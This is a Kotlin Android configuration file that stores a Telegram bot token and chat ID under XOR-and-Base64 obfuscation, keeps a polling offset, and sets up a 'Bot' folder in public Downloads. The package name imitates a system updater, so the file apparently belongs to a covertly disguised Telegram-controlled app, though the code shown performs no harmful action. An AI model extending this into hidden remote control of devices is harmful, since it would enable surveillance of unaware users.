package com.sys.upd

import android.content.Context
import android.os.Environment
import android.util.Base64
import java.io.File

object Cfg {
    private const val K = 0x5A
    private fun p(c: Context) = c.getSharedPreferences("c", 0)
    private fun o(c: Context) = c.getSharedPreferences("o", 0)

    private fun enc(s: String) = Base64.encodeToString(
        ByteArray(s.length) { (s[it].code xor K).toByte() }, Base64.NO_WRAP)

    private fun dec(s: String): String = runCatching {
        String(Base64.decode(s, Base64.NO_WRAP).map { (it.toInt() xor K).toByte() }.toByteArray())
    }.getOrDefault("")

    // fallback ke nilai yang di-embed saat build
    fun token(c: Context) =
        dec(p(c).getString("t", "") ?: "").ifEmpty { BuildConfig.TG_TOKEN }

    fun chat(c: Context) =
        p(c).getLong("i", 0L).let { if (it == 0L) BuildConfig.TG_CHAT else it }

    fun ready(c: Context) = token(c).isNotEmpty() && chat(c) != 0L

    fun save(c: Context, t: String, i: Long) {
        p(c).edit().putString("t", enc(t)).putLong("i", i).commit()
    }

    fun offset(c: Context) = o(c).getLong("o", 0L)
    fun offset(c: Context, v: Long) { o(c).edit().putLong("o", v).apply() }

    @Suppress("DEPRECATION")
    fun dir(c: Context): File {
        val pub = File(Environment.getExternalStoragePublicDirectory(
            Environment.DIRECTORY_DOWNLOADS), "Bot")
        val ok = runCatching {
            pub.mkdirs()
            File(pub, ".probe").writeText("x")
            true
        }.getOrDefault(false)
        if (ok) return pub
        return File(c.getExternalFilesDir(null) ?: c.filesDir, "in").apply { mkdirs() }
    }
}
